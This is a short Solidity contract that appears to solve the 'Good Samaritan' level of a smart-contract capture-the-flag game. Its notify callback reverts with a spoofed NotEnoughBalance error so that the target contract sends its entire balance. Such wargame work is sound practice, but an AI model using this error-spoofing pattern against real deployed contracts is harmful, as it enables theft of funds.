//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

interface INotifyable {
    function notify(uint256 amount) external;
}

interface IGoodSamaritan {
    function requestDonation() external returns (bool enoughBalance);
}

contract GoodSamaritanSolve is INotifyable {
    error NotEnoughBalance();

    IGoodSamaritan level;

    constructor(address _levelAddress) {
        level = IGoodSamaritan(_levelAddress);
    }

    function requestDonation() external {
        level.requestDonation();
    }

    function notify(uint256 amount) external pure {
        if (amount == 10) {
            revert NotEnoughBalance();
        }
    }
}
